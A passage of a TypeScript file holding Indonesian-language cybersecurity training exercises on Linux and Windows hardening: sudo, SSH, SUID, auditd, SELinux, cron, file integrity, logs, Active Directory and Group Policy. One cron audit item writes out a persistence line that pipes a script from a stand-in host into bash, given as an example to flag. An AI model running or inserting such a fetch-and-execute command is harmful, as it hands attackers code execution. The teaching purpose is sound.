import type { PracticeSession } from "./practice"
import { isi, kode, pilih, sesi, tandai, term, urut } from "./practice-build"

/* Praktik Keamanan Siber course 7-8 (16 lesson). */

export const PRACTICE_CYBER_D: Record<number, PracticeSession[]> = {
  7: [
    // sudo
    sesi(
      "Siapa boleh jadi root sebentar",
      "Di server produksi perusahaan logistik Jakarta, semua staf IT bisa sudo tanpa password ke perintah apa pun. Kamu merapikan hak istimewa ini.",
      "Kamu bisa membatasi sudo seminimal kebutuhan dan mengaudit pemakaiannya.",
      [
        tandai(
          "Audit aturan sudo",
          "Tandai baris aturan sudo yang berbahaya.",
          ["Aturan", "Keterangan"],
          [
            ["%staf ALL=(ALL) NOPASSWD: ALL", "semua staf, semua perintah, tanpa password"],
            ["deploy ALL=(root) /usr/bin/systemctl restart aplikasi", "hanya restart satu layanan"],
            ["sari ALL=(ALL) ALL", "satu admin senior, dengan password"],
            ["%magang ALL=(ALL) NOPASSWD: /bin/bash", "magang bisa membuka shell root"],
          ],
          [0, 3],
          [
            "NOPASSWD untuk semua perintah sama dengan root permanen.",
            "Aturan staf tanpa password dan magang membuka bash root adalah berbahaya.",
          ],
          "sudo yang longgar menghapus batas antara pengguna biasa dan root.",
          "2 aturan sudo berbahaya ditandai untuk dicabut."
        ),
        kode(
          "Tulis aturan sudo yang sempit",
          "Tulis aturan sudoers agar grup deploy hanya boleh me-restart layanan aplikasi, dengan password.",
          "sudoers",
          "# aturan untuk grup deploy\n",
          [
            ["Grup deploy disebut", "%deploy"],
            ["Hanya perintah restart aplikasi", "systemctl restart aplikasi"],
            ["Tidak memberi semua perintah", "^(?!.*NOPASSWD:\\s*ALL)[\\s\\S]*$"],
          ],
          "%deploy ALL=(root) /usr/bin/systemctl restart aplikasi",
          [
            "Format: %grup host=(pengguna) perintah persis.",
            "%deploy ALL=(root) /usr/bin/systemctl restart aplikasi",
          ],
          "Aturan sudo yang sempit memberi kemampuan persis yang dibutuhkan, tidak lebih.",
          "Aturan sudo deploy diterapkan sempit dan tercatat."
        ),
        pilih(
          "Tantangan: sudo tanpa password untuk otomatisasi",
          "Skrip deployment butuh sudo tanpa password. Cara yang benar?",
          [
            [
              "Izinkan NOPASSWD hanya untuk perintah persis yang dibutuhkan skrip, atas nama akun layanan khusus",
              true,
              "Otomatisasi jalan, dan akun layanan tidak bisa melakukan hal lain sebagai root.",
            ],
            [
              "Beri NOPASSWD ALL ke akun skrip agar tidak repot",
              false,
              "Akun skrip yang bocor menjadi root penuh tanpa password. Kemudahan sesaat, risiko permanen.",
            ],
            [
              "Tanam password root di dalam skrip",
              false,
              "Password root di skrip akan tersebar ke repositori dan cadangan. Itu kebocoran yang menunggu terjadi.",
            ],
          ],
          [
            "Persempit perintahnya, khususkan akunnya.",
            "NOPASSWD hanya untuk perintah persis pada akun layanan.",
          ],
          "Otomatisasi dan least privilege bisa berjalan bersama dengan aturan yang sempit.",
          "Deployment otomatis berjalan dengan NOPASSWD terbatas satu perintah."
        ),
      ],
      "sudo memberi hak root sementara yang tercatat. Aturannya harus sesempit kebutuhan.",
      [
        "NOPASSWD ALL sama dengan root permanen",
        "Aturan sudo menyebut perintah persis",
        "Pemakaian sudo diaudit lewat log",
      ]
    ),
    // SSH Hardening
    sesi(
      "Memperkeras pintu SSH server",
      "Server aplikasi perusahaan di Bandung menerima login SSH password dari seluruh internet dan log-nya penuh tebakan. Kamu memperkerasnya.",
      "Kamu bisa menerapkan pengerasan SSH standar tanpa mengunci diri sendiri.",
      [
        urut(
          "Urutkan pengerasan tanpa mengunci diri",
          "Susun urutan yang aman agar kamu tidak terkunci dari server sendiri.",
          [
            "Pasang kunci SSH dan uji login kunci berhasil",
            "Matikan login password di konfigurasi sshd",
            "Matikan login root langsung lewat SSH",
            "Muat ulang sshd dan uji login baru dari sesi terpisah",
          ],
          [
            "Jalur masuk baru harus terbukti jalan sebelum jalur lama ditutup.",
            "Kunci teruji dulu, baru matikan password dan root, lalu verifikasi.",
          ],
          "Urutan yang salah dalam pengerasan SSH adalah penyebab klasik terkunci dari server sendiri.",
          "SSH terperkeras tanpa insiden terkunci: kunci saja, root ditutup."
        ),
        kode(
          "Tulis konfigurasi sshd yang keras",
          "Lengkapi konfigurasi sshd simulasi ini: hanya kunci, root tidak boleh login langsung.",
          "sshd_config",
          "Port 22\n# tambahkan pengerasan di sini\n",
          [
            ["Login password dimatikan", "PasswordAuthentication\\s+no"],
            ["Login root dimatikan", "PermitRootLogin\\s+no"],
          ],
          "Port 22\nPasswordAuthentication no\nPermitRootLogin no\nPubkeyAuthentication yes",
          [
            "Dua baris: PasswordAuthentication dan PermitRootLogin, keduanya no.",
            "PasswordAuthentication no dan PermitRootLogin no.",
          ],
          "Dua baris ini menutup hampir semua serangan tebakan SSH.",
          "Konfigurasi sshd diterapkan: kunci saja, root tidak langsung."
        ),
        tandai(
          "Tantangan: audit kunci yang beredar",
          "Tandai baris authorized_keys yang harus dicabut.",
          ["Kunci", "Keterangan"],
          [
            ["sari@laptop", "admin aktif, kunci terpasang bulan lalu"],
            ["budi@pc-lama", "budi keluar perusahaan tahun lalu"],
            ["deploy@ci", "akun layanan deployment aktif"],
            ["tidak dikenal", "tanpa komentar, ditambahkan tengah malam"],
          ],
          [1, 3],
          [
            "Kunci mantan karyawan dan kunci tak dikenal adalah pintu tanpa pemilik.",
            "Kunci budi dan kunci tak dikenal tengah malam harus dicabut dan diselidiki.",
          ],
          "authorized_keys adalah daftar pintu. Audit isinya seperti mengaudit kunci fisik.",
          "2 kunci dicabut, kunci tak dikenal diselidiki sebagai kemungkinan kompromi."
        ),
      ],
      "SSH yang keras memakai kunci, menutup root dan password, dan mengaudit kunci yang beredar.",
      [
        "Uji kunci sebelum mematikan password",
        "PermitRootLogin no dan PasswordAuthentication no",
        "Audit authorized_keys berkala",
      ]
    ),
    // SUID
    sesi(
      "File yang berjalan sebagai pemiliknya",
      "Audit server perusahaan di Semarang menemukan beberapa file berbit SUID. Sebagian normal, sebagian mencurigakan. Kamu memilahnya.",
      "Kamu bisa mengenali SUID yang sah dan yang berbahaya.",
      [
        term(
          "Cari file SUID di sistem",
          "Jalankan perintah untuk menemukan file berbit SUID di seluruh filesystem.",
          "admin@server:~$ (cari file SUID di /)",
          ["^find\\s+\\/\\s+-perm\\s+-4000", "^find\\s+\\/\\s+-perm\\s+-u=s"],
          [
            "find dengan -perm untuk bit izin khusus.",
            "Coba: find / -perm -4000 2>/dev/null",
          ],
          "find -perm -4000 mendaftar semua file yang berjalan sebagai pemiliknya.",
          "/usr/bin/passwd\n/usr/bin/sudo\n/opt/aplikasi/backup-helper\n/tmp/.sembunyi",
          [["^ls\\b", "ls tidak mencari ke seluruh filesystem. Pakai find."]]
        ),
        tandai(
          "Pilah SUID yang mencurigakan",
          "Dari hasil pencarian, tandai file SUID yang mencurigakan.",
          ["File", "Keterangan"],
          [
            ["/usr/bin/passwd", "bawaan sistem, perlu SUID untuk mengubah password"],
            ["/usr/bin/sudo", "bawaan sistem, memang SUID root"],
            ["/opt/aplikasi/backup-helper", "buatan sendiri, SUID root, bisa menjalankan perintah bebas"],
            ["/tmp/.sembunyi", "file tersembunyi di folder sementara, SUID root"],
          ],
          [2, 3],
          [
            "SUID bawaan sistem di /usr/bin itu normal. Di luar itu patut dicurigai.",
            "backup-helper buatan sendiri dan file tersembunyi di /tmp adalah mencurigakan.",
          ],
          "SUID root yang salah tempat adalah jalan pintas menjadi root bagi pengguna biasa.",
          "2 SUID mencurigakan ditandai untuk dicabut dan diselidiki."
        ),
        pilih(
          "Tantangan: aplikasi butuh hak khusus",
          "backup-helper memang perlu membaca file milik root. Cara yang lebih aman daripada SUID root bebas?",
          [
            [
              "Batasi kemampuannya: hanya perintah backup persis, atau jalankan sebagai layanan terbatas dengan hak minimal",
              true,
              "Fungsi backup tetap jalan tanpa memberi jalan menjadi root penuh.",
            ],
            [
              "Biarkan SUID root, toh buatan tim sendiri",
              false,
              "Buatan sendiri yang bisa menjalankan perintah bebas sebagai root adalah celah eskalasi untuk siapa pun yang bisa memanggilnya.",
            ],
            [
              "Sembunyikan file-nya lebih dalam",
              false,
              "Menyembunyikan bukan mengamankan. Pencarian find tetap menemukannya.",
            ],
          ],
          [
            "Beri kemampuan persis yang dibutuhkan, bukan root penuh.",
            "Batasi perintahnya atau pakai layanan berhak minimal.",
          ],
          "SUID adalah hak istimewa yang harus sesempit mungkin, seperti sudo.",
          "backup-helper diganti layanan terbatas, SUID root dicabut."
        ),
      ],
      "Bit SUID membuat file berjalan sebagai pemiliknya. Yang sah sedikit, yang asing berbahaya.",
      [
        "find / -perm -4000 mendaftar SUID",
        "SUID di luar bawaan sistem dicurigai",
        "Batasi kemampuan, jangan beri root bebas",
      ]
    ),
    // auditd
    sesi(
      "Mencatat siapa mengubah apa",
      "File konfigurasi penting di server keuangan perusahaan Jakarta berubah tanpa ada yang mengaku. Kamu memasang auditd agar perubahan berikutnya tercatat pelakunya.",
      "Kamu bisa memasang aturan audit untuk file dan perintah sensitif.",
      [
        kode(
          "Tulis aturan audit file konfigurasi",
          "Tulis aturan auditd untuk mencatat setiap perubahan pada /etc/aplikasi/keuangan.conf dengan label keuangan.",
          "aturan auditd",
          "# aturan audit file keuangan\n",
          [
            ["Memantau path file keuangan", "-w\\s+/etc/aplikasi/keuangan\\.conf"],
            ["Mencatat penulisan dan perubahan atribut", "-p\\s*wa"],
            ["Diberi label kunci keuangan", "-k\\s*keuangan"],
          ],
          "-w /etc/aplikasi/keuangan.conf -p wa -k keuangan",
          [
            "Format: -w path -p wa -k label.",
            "-w /etc/aplikasi/keuangan.conf -p wa -k keuangan",
          ],
          "Aturan -w memantau file, -p wa mencatat tulis dan ubah atribut, -k memberi label pencarian.",
          "Aturan audit terpasang, perubahan file keuangan kini tercatat pelakunya."
        ),
        term(
          "Cari kejadian audit berlabel keuangan",
          "Jalankan perintah untuk mencari catatan audit dengan label keuangan.",
          "admin@server:~$ (cari audit berlabel keuangan)",
          ["^ausearch\\s+-k\\s+keuangan\\b", "^sudo\\s+ausearch\\s+-k\\s+keuangan\\b"],
          [
            "Alat pencari audit adalah ausearch, -k untuk label.",
            "Coba: ausearch -k keuangan",
          ],
          "ausearch menyaring catatan audit berdasarkan label yang kamu pasang di aturan.",
          "type=SYSCALL msg=audit(…): auid=1001 comm=\"vim\" exe=\"/usr/bin/vim\" key=\"keuangan\"",
          [["^grep\\b", "grep log mentah bisa, tetapi ausearch adalah alat khusus audit."]]
        ),
        pilih(
          "Tantangan: audit yang tidak pernah dibaca",
          "Aturan audit terpasang tetapi tidak ada yang pernah memeriksa catatannya. Penilaianmu?",
          [
            [
              "Audit tanpa peninjauan dan alert hanya menumpuk data, jadwalkan peninjauan dan kirim ke SIEM",
              true,
              "Benar. Nilai audit ada pada peninjauan dan peringatan, bukan pada penumpukan catatan.",
            ],
            [
              "Sudah aman karena tercatat",
              false,
              "Catatan yang tidak dibaca tidak menghentikan atau mengungkap apa pun tepat waktu.",
            ],
            [
              "Matikan audit agar disk hemat",
              false,
              "Menghemat disk dengan membutakan diri adalah pertukaran yang buruk.",
            ],
          ],
          [
            "Deteksi butuh mata atau mesin yang memperhatikan.",
            "Peninjauan berkala dan alert membuat audit berguna.",
          ],
          "auditd adalah saksi. Saksi yang tidak pernah ditanya tidak membantu.",
          "Catatan audit kini mengalir ke SIEM dengan alert perubahan file keuangan."
        ),
      ],
      "auditd mencatat siapa mengubah apa di level kernel, asal catatannya ditinjau.",
      [
        "Aturan -w path -p wa -k label",
        "ausearch -k label mencari catatannya",
        "Audit tanpa peninjauan tidak berguna",
      ]
    ),
    // SELinux
    sesi(
      "Aplikasi ditolak SELinux",
      "Setelah pembaruan, aplikasi web perusahaan di Yogyakarta gagal membaca file unggahan dan log menunjukkan penolakan SELinux. Developer meminta SELinux dimatikan saja.",
      "Kamu bisa menyelesaikan penolakan SELinux tanpa mematikannya.",
      [
        pilih(
          "Tanggapi permintaan mematikan SELinux",
          "Developer meminta SELinux dimatikan agar aplikasi jalan. Keputusanmu?",
          [
            [
              "Menolak mematikan, periksa konteks file unggahan dan perbaiki labelnya",
              true,
              "Benar. Penolakan biasanya soal label konteks yang salah, bukan SELinux yang jahat.",
            ],
            [
              "Matikan SELinux selamanya agar tidak mengganggu",
              false,
              "Mematikan SELinux membuang lapisan penahanan yang membatasi dampak kompromi aplikasi web.",
            ],
            [
              "Biarkan aplikasi mati sampai developer menyerah",
              false,
              "Aplikasi harus jalan dan SELinux harus tetap hidup. Perbaiki labelnya.",
            ],
          ],
          [
            "Penolakan SELinux hampir selalu soal konteks yang tidak cocok.",
            "Perbaiki label file, bukan matikan penjaganya.",
          ],
          "SELinux membatasi apa yang boleh disentuh proses, bahkan bila proses itu terkompromi.",
          "SELinux tetap enforcing, label folder unggahan diperbaiki, aplikasi jalan."
        ),
        term(
          "Lihat konteks keamanan file",
          "Jalankan perintah untuk melihat konteks SELinux folder unggahan /var/www/unggahan.",
          "admin@server:~$ (lihat konteks SELinux folder unggahan)",
          ["^ls\\s+-Z\\s+.*unggahan", "^ls\\s+-Zd\\s+\\/var\\/www\\/unggahan"],
          [
            "ls dengan opsi -Z menampilkan konteks SELinux.",
            "Coba: ls -Zd /var/www/unggahan",
          ],
          "ls -Z menunjukkan label konteks yang menentukan proses mana boleh mengakses file.",
          "unconfined_u:object_r:default_t:s0 /var/www/unggahan",
          [["^ls\\s+-l\\b", "ls -l menampilkan izin biasa, bukan konteks SELinux. Tambahkan -Z."]]
        ),
        isi(
          "Tantangan: label yang benar untuk unggahan web",
          "Folder unggahan harus bisa ditulis aplikasi web. Isi tipe konteks yang benar dan perintah pemulihannya.",
          [
            {
              label: "Tipe konteks folder unggahan web",
              terima: ["httpd_sys_rw_content_t"],
              opsi: ["httpd_sys_rw_content_t", "default_t", "etc_t"],
            },
            {
              label: "Perintah memulihkan konteks sesuai kebijakan",
              terima: ["restorecon", "restorecon -rv"],
              opsi: ["restorecon", "chmod 777", "setenforce 0"],
            },
          ],
          "Folder unggahan dilabeli {0}, lalu {1} memastikan label bertahan sesuai kebijakan.",
          [
            "Tipe rw untuk konten web yang ditulis aplikasi.",
            "httpd_sys_rw_content_t dan restorecon.",
          ],
          "Label yang benar membuat SELinux mengizinkan yang sah dan tetap menolak yang lain.",
          "Konteks folder unggahan benar, aplikasi menulis tanpa mematikan SELinux."
        ),
      ],
      "SELinux adalah kendali akses wajib: proses hanya menyentuh yang labelnya mengizinkan.",
      [
        "Penolakan biasanya soal label, bukan untuk dimatikan",
        "ls -Z melihat konteks, restorecon memulihkannya",
        "SELinux menahan dampak kompromi aplikasi",
      ]
    ),
    // Cron
    sesi(
      "Tugas terjadwal yang disusupi",
      "Server perusahaan di Medan menjalankan backup lewat cron tiap malam. Audit menemukan skrip backup bisa diubah semua pengguna.",
      "Kamu bisa mengamankan tugas cron dan mengenali penyalahgunaannya untuk persistensi.",
      [
        tandai(
          "Audit tugas terjadwal",
          "Tandai baris cron yang berbahaya.",
          ["Tugas", "Keterangan"],
          [
            ["0 2 * * * root /opt/backup.sh", "skrip milik root, izin 755"],
            ["*/5 * * * * www-data curl situs-asing.example/x.sh | bash", "mengunduh dan menjalankan skrip asing tiap 5 menit"],
            ["30 3 * * 0 admin /opt/bersih-log.sh", "mingguan, skrip milik admin"],
            ["* * * * * root /tmp/.tersembunyi", "program tersembunyi tiap menit sebagai root"],
          ],
          [1, 3],
          [
            "Cron yang mengunduh skrip asing dan program tersembunyi adalah persistensi penyerang.",
            "curl pipe bash tiap 5 menit dan /tmp/.tersembunyi sebagai root adalah berbahaya.",
          ],
          "Cron adalah tempat favorit penyerang menanam persistensi agar kembali setelah restart.",
          "2 tugas cron berbahaya ditandai sebagai insiden dan dicabut."
        ),
        pilih(
          "Amankan skrip backup",
          "Skrip backup yang dijalankan root bisa diubah semua pengguna. Perbaikan yang benar?",
          [
            [
              "Ubah pemilik skrip ke root dan izinnya 700, foldernya juga tidak bisa ditulis pengguna lain",
              true,
              "Benar. Yang dijalankan root hanya boleh diubah root.",
            ],
            [
              "Biarkan, semua pengguna adalah karyawan tepercaya",
              false,
              "Satu akun karyawan yang terkompromi bisa mengubah skrip dan mendapat root malam berikutnya.",
            ],
            [
              "Jalankan backup lebih sering agar cepat ketahuan",
              false,
              "Frekuensi tidak memperbaiki izin. Skrip tetap bisa disusupi.",
            ],
          ],
          [
            "Skrip yang berjalan sebagai root adalah jalan menjadi root.",
            "Pemilik root, izin 700, folder terlindung.",
          ],
          "Izin skrip terjadwal sama pentingnya dengan isi skripnya.",
          "Skrip backup kini milik root berizin 700."
        ),
        isi(
          "Tantangan: baca jadwal cron",
          "Baris cron: 30 2 * * 1-5 root /opt/laporan.sh. Isi kapan laporan berjalan.",
          [
            { label: "Jam dan menit", terima: ["02:30", "2:30", "pukul 02.30"], placeholder: "jj:mm" },
            {
              label: "Hari berjalan",
              terima: ["senin sampai jumat", "senin-jumat", "hari kerja"],
              opsi: ["Senin sampai Jumat", "Setiap hari", "Sabtu dan Minggu"],
            },
          ],
          "Laporan berjalan pukul {0} pada {1}.",
          [
            "Format cron: menit jam tanggal bulan hari.",
            "30 2 berarti 02:30, 1-5 berarti Senin sampai Jumat.",
          ],
          "Membaca jadwal cron adalah keterampilan audit dasar.",
          "Jadwal laporan terbaca: 02:30 Senin sampai Jumat."
        ),
      ],
      "Cron menjalankan tugas terjadwal dan menjadi tempat persistensi favorit penyerang.",
      [
        "Skrip root hanya boleh diubah root",
        "curl pipe bash di cron adalah tanda kompromi",
        "Format cron: menit jam tanggal bulan hari",
      ]
    ),
    // File Integrity
    sesi(
      "File sistem berubah diam-diam",
      "Setelah insiden kecil, tim keamanan perusahaan asuransi Jakarta ingin tahu bila file sistem penting berubah tanpa izin. Kamu memasang pemantauan integritas file.",
      "Kamu bisa memakai hash dan pemantauan integritas untuk mendeteksi perubahan.",
      [
        term(
          "Hitung sidik jari file penting",
          "Jalankan perintah untuk menghitung hash SHA-256 file /etc/passwd sebagai garis dasar.",
          "admin@server:~$ (hash SHA-256 /etc/passwd)",
          ["^sha256sum\\s+\\/etc\\/passwd\\b"],
          [
            "Alat hash SHA-256 adalah sha256sum diikuti path file.",
            "Coba: sha256sum /etc/passwd",
          ],
          "Hash adalah sidik jari isi file. Berubah satu byte, hash berubah total.",
          "9f2c…a41b  /etc/passwd",
          [["^md5sum", "MD5 sudah lemah. Gunakan SHA-256 untuk integritas."]]
        ),
        urut(
          "Bangun pemantauan integritas yang benar",
          "Susun urutan memasang pemantauan integritas file.",
          [
            "Pastikan sistem bersih, lalu buat garis dasar hash file penting",
            "Simpan garis dasar di tempat yang tidak bisa diubah penyerang",
            "Jadwalkan pemeriksaan berkala membandingkan hash saat ini",
            "Kirim alert bila ada perubahan di luar jendela pemeliharaan",
          ],
          [
            "Garis dasar dari sistem yang sudah terkompromi tidak berguna.",
            "Sistem bersih, garis dasar aman, periksa berkala, alert perubahan.",
          ],
          "Integritas file mendeteksi perubahan yang lolos dari pencegahan.",
          "Pemantauan integritas aktif dengan garis dasar tersimpan aman."
        ),
        pilih(
          "Tantangan: hash berubah setelah update resmi",
          "Setelah pembaruan paket resmi, banyak hash file sistem berubah dan alert berbunyi. Tanggapan yang benar?",
          [
            [
              "Verifikasi perubahan berasal dari pembaruan resmi, lalu perbarui garis dasar dengan catatan",
              true,
              "Benar. Perubahan sah diakui dan garis dasar diperbarui secara terkendali.",
            ],
            [
              "Abaikan semua alert integritas mulai sekarang",
              false,
              "Mengabaikan alert membuat pemantauan tidak berguna saat perubahan jahat benar-benar terjadi.",
            ],
            [
              "Kembalikan semua file ke versi lama",
              false,
              "Mengembalikan tambalan keamanan resmi membuka lagi celah yang baru ditutup.",
            ],
          ],
          [
            "Bedakan perubahan sah dan perubahan jahat, jangan matikan alarmnya.",
            "Verifikasi sumber perubahan, perbarui garis dasar tercatat.",
          ],
          "Pemantauan integritas hidup dari disiplin membedakan perubahan sah dan jahat.",
          "Garis dasar diperbarui setelah verifikasi pembaruan resmi."
        ),
      ],
      "Integritas file memakai hash untuk membuktikan file tidak berubah tanpa izin.",
      [
        "Hash berubah total bila isi berubah sedikit",
        "Garis dasar dibuat dari sistem bersih dan disimpan aman",
        "Alert perubahan diverifikasi, bukan diabaikan",
      ]
    ),
    // Log Rotation
    sesi(
      "Log yang memakan disk dan menyembunyikan bukti",
      "Server aplikasi perusahaan di Palembang disknya penuh oleh log, dan penyerang yang pernah masuk menghapus log untuk menyembunyikan jejak. Kamu menata rotasi dan pengiriman log.",
      "Kamu bisa mengatur rotasi log dan melindungi log dari penghapusan.",
      [
        kode(
          "Tulis aturan rotasi log aplikasi",
          "Lengkapi aturan logrotate simulasi ini: rotasi harian, simpan 14 arsip, kompres.",
          "logrotate",
          "/var/log/aplikasi/*.log {\n    missingok\n    notifempty\n}",
          [
            ["Rotasi harian", "daily"],
            ["Simpan 14 arsip", "rotate\\s+14"],
            ["Kompres arsip", "compress"],
          ],
          "/var/log/aplikasi/*.log {\n    daily\n    rotate 14\n    compress\n    missingok\n    notifempty\n}",
          [
            "Tiga kata kunci: daily, rotate angka, compress.",
            "daily, rotate 14, compress.",
          ],
          "Rotasi harian dengan 14 arsip terkompres menjaga disk dan riwayat dua minggu.",
          "Aturan logrotate diterapkan, disk terkendali."
        ),
        pilih(
          "Lindungi log dari penghapusan penyerang",
          "Penyerang menghapus log lokal setelah masuk. Perlindungan yang benar?",
          [
            [
              "Kirim log secara real-time ke server log terpisah yang tidak bisa dijangkau penyerang",
              true,
              "Benar. Log yang sudah terkirim keluar tidak bisa dihapus dari server yang terkompromi.",
            ],
            [
              "Sembunyikan folder log dengan nama acak",
              false,
              "Penyerang yang sudah root akan menemukan folder apa pun. Menyembunyikan bukan melindungi.",
            ],
            [
              "Matikan pencatatan log sensitif",
              false,
              "Tanpa log tidak ada bukti sama sekali. Itu membantu penyerang.",
            ],
          ],
          [
            "Bukti harus keluar dari jangkauan penyerang secepatnya.",
            "Pengiriman log terpusat real-time adalah jawabannya.",
          ],
          "Log terpusat adalah asuransi bukti saat server terkompromi.",
          "Log kini mengalir real-time ke server log terpisah."
        ),
        isi(
          "Tantangan: masa simpan log",
          "Kebijakan perusahaan: log keamanan disimpan 1 tahun untuk kebutuhan audit. Isi pengaturan yang memenuhi tanpa memenuhi disk server aplikasi.",
          [
            {
              label: "Rotasi di server aplikasi",
              terima: ["harian", "daily"],
              opsi: ["Harian", "Tahunan", "Tidak dirotasi"],
            },
            {
              label: "Arsip jangka panjang disimpan di",
              terima: ["server log terpisah", "server log", "penyimpanan terpusat"],
              opsi: ["Server log terpisah", "Disk server aplikasi", "Laptop admin"],
            },
          ],
          "Rotasi {0} di server aplikasi, arsip 1 tahun di {1}.",
          [
            "Server aplikasi menyimpan pendek, arsip panjang di tempat khusus.",
            "Rotasi harian lokal, arsip tahunan terpusat.",
          ],
          "Masa simpan panjang dan disk lokal yang sehat dicapai dengan pemisahan tempat.",
          "Kebijakan log terpenuhi: rotasi harian lokal, arsip setahun terpusat."
        ),
      ],
      "Rotasi log menjaga disk, pengiriman terpusat menjaga bukti dari penghapusan.",
      [
        "daily, rotate, compress adalah inti logrotate",
        "Log dikirim keluar server secara real-time",
        "Arsip panjang di penyimpanan terpusat",
      ]
    ),
  ],
  8: [
    // Active Directory
    sesi(
      "Satu pintu login untuk seluruh kantor",
      "Perusahaan manufaktur di Cikarang punya 300 karyawan dan tiap aplikasi punya akun sendiri-sendiri. Kamu merancang Active Directory sebagai pusat identitas.",
      "Kamu bisa menjelaskan peran AD dan menata grup serta akun istimewa dengan aman.",
      [
        pilih(
          "Manfaat utama AD untuk perusahaan ini",
          "Manfaat keamanan terbesar memusatkan identitas di AD?",
          [
            [
              "Satu akun per karyawan: karyawan keluar cukup dinonaktifkan sekali untuk semua aplikasi",
              true,
              "Benar. Siklus hidup identitas terpusat menutup akun yatim di aplikasi yang terlupakan.",
            ],
            [
              "Password tidak diperlukan lagi di mana pun",
              false,
              "AD tetap memakai kredensial dan sebaiknya MFA. Yang terpusat adalah pengelolaannya.",
            ],
            [
              "Semua karyawan jadi admin agar mudah",
              false,
              "Kebalikannya. AD memungkinkan hak dibedakan dengan rapi per grup.",
            ],
          ],
          [
            "Masalah akun tersebar adalah pencabutan yang tidak tuntas.",
            "Satu identitas terpusat, satu titik nonaktifkan.",
          ],
          "Identitas terpusat adalah fondasi kendali akses perusahaan.",
          "AD dirancang sebagai pusat identitas 300 karyawan."
        ),
        tandai(
          "Audit grup istimewa AD",
          "Tandai baris keanggotaan grup yang berbahaya.",
          ["Grup", "Anggota", "Keterangan"],
          [
            ["Domain Admins", "2 admin IT senior", "sesuai kebutuhan"],
            ["Domain Admins", "akun layanan backup lama", "password tidak diganti 3 tahun"],
            ["Helpdesk", "5 staf support", "hak reset password pengguna biasa"],
            ["Domain Admins", "akun direktur untuk kenyamanan", "dipakai harian untuk email"],
            ["Staf Produksi", "120 karyawan", "akses aplikasi produksi"],
          ],
          [1, 3],
          [
            "Domain Admins adalah kunci kerajaan. Siapa yang tidak seharusnya di sana?",
            "Akun layanan lama berpassword tua dan akun direktur harian di Domain Admins adalah berbahaya.",
          ],
          "Grup istimewa yang membengkak adalah jalan pintas penyerang menguasai domain.",
          "2 anggota Domain Admins dicabut, grup istimewa kini ramping."
        ),
        urut(
          "Tantangan: karyawan keluar perusahaan",
          "Susun urutan penonaktifan akun karyawan yang keluar hari ini.",
          [
            "Nonaktifkan akun AD pada jam keluar yang disepakati",
            "Cabut sesi dan token aplikasi yang terhubung",
            "Alihkan kepemilikan file dan email sesuai kebijakan",
            "Hapus akun setelah masa retensi yang ditetapkan",
          ],
          [
            "Nonaktifkan dulu, hapus belakangan setelah retensi.",
            "Nonaktifkan, cabut sesi, alihkan data, hapus setelah retensi.",
          ],
          "Penonaktifan terpusat yang cepat menutup akses mantan karyawan di semua aplikasi sekaligus.",
          "Prosedur keluar karyawan berjalan tuntas dalam satu jam."
        ),
      ],
      "Active Directory memusatkan identitas, grup, dan kebijakan untuk seluruh domain Windows.",
      [
        "Satu akun per orang, satu titik nonaktifkan",
        "Domain Admins dijaga seramping mungkin",
        "Akun layanan istimewa diaudit passwordnya",
      ]
    ),
    // Group Policy
    sesi(
      "Kebijakan untuk 300 komputer sekaligus",
      "Kamu admin IT perusahaan di Semarang. Semua komputer karyawan harus mengunci layar otomatis, memakai password kuat, dan tidak bisa memasang USB sembarangan.",
      "Kamu bisa memakai Group Policy untuk menerapkan kebijakan keamanan massal.",
      [
        isi(
          "Pilih kebijakan yang tepat",
          "Isi pengaturan Group Policy untuk tiap kebutuhan.",
          [
            {
              label: "Layar terkunci setelah 5 menit diam",
              terima: ["screen lock", "kunci layar", "screen saver timeout"],
              opsi: ["Kunci layar otomatis", "Wallpaper seragam", "Jam dinding"],
            },
            {
              label: "Password minimal 12 karakter",
              terima: ["kebijakan password", "password policy"],
              opsi: ["Kebijakan password", "Kebijakan wallpaper", "Kebijakan printer"],
            },
            {
              label: "Blokir USB storage",
              terima: ["device control", "kontrol perangkat", "removable storage"],
              opsi: ["Kontrol perangkat USB", "Kebijakan suara", "Kebijakan font"],
            },
          ],
          "Kebijakan diterbitkan: {0}, {1}, dan {2} untuk semua komputer karyawan.",
          [
            "Tiga kebutuhan, tiga area kebijakan: layar, password, perangkat.",
            "Kunci layar otomatis, kebijakan password, kontrol perangkat USB.",
          ],
          "Group Policy menerapkan kebijakan yang sama ke ratusan komputer tanpa kunjungan satu per satu.",
          "Tiga kebijakan keamanan diterbitkan ke seluruh domain."
        ),
        pilih(
          "Uji kebijakan sebelum menyebar",
          "Kebijakan baru akan diterapkan ke 300 komputer. Cara yang benar?",
          [
            [
              "Terapkan dulu ke OU uji berisi beberapa komputer, verifikasi, baru perluas",
              true,
              "Benar. Kesalahan kebijakan tertangkap di kelompok kecil, bukan melumpuhkan perusahaan.",
            ],
            [
              "Langsung ke semua komputer Jumat sore",
              false,
              "Kebijakan yang salah akan melumpuhkan 300 komputer dan tim IT pulang. Resep bencana akhir pekan.",
            ],
            [
              "Kirim email instruksi agar karyawan mengatur sendiri",
              false,
              "Instruksi manual tidak konsisten dan tidak bisa diverifikasi. Itulah gunanya Group Policy.",
            ],
          ],
          [
            "Perubahan massal selalu diuji di kelompok kecil dulu.",
            "OU uji, verifikasi, baru perluas bertahap.",
          ],
          "Kekuatan Group Policy adalah jangkauannya, dan itu juga risikonya.",
          "Kebijakan teruji di OU uji lalu menyebar bertahap tanpa insiden."
        ),
        tandai(
          "Tantangan: kebijakan yang melemahkan",
          "Tandai baris pengaturan Group Policy yang melemahkan keamanan.",
          ["Pengaturan", "Nilai"],
          [
            ["Panjang password minimum", "12 karakter"],
            ["Kunci layar otomatis", "nonaktif"],
            ["Windows Update otomatis", "aktif, terjadwal malam"],
            ["Firewall Windows", "nonaktif untuk semua profil"],
            ["Audit login gagal", "aktif"],
          ],
          [1, 3],
          [
            "Cari yang dimatikan padahal melindungi.",
            "Kunci layar nonaktif dan firewall nonaktif adalah pelemahan.",
          ],
          "Kebijakan yang salah arah sama berbahayanya dengan tidak ada kebijakan.",
          "2 kebijakan pelemah diperbaiki: kunci layar dan firewall aktif kembali."
        ),
      ],
      "Group Policy adalah tuas kendali massal komputer domain Windows.",
      [
        "Kebijakan diterapkan terpusat dan konsisten",
        "Uji di OU kecil sebelum menyebar",
        "Audit kebijakan yang melemahkan",
      ]
    ),
    // Event 4625
    sesi(
      "Ribuan login gagal semalam",
      "Pagi ini kamu admin server Windows perusahaan distribusi di Surabaya. Log keamanan menunjukkan ribuan Event 4625 semalam.",
      "Kamu bisa membaca Event 4625 dan menindaklanjuti serangan tebakan password.",
      [
        isi(
          "Kenali Event 4625",
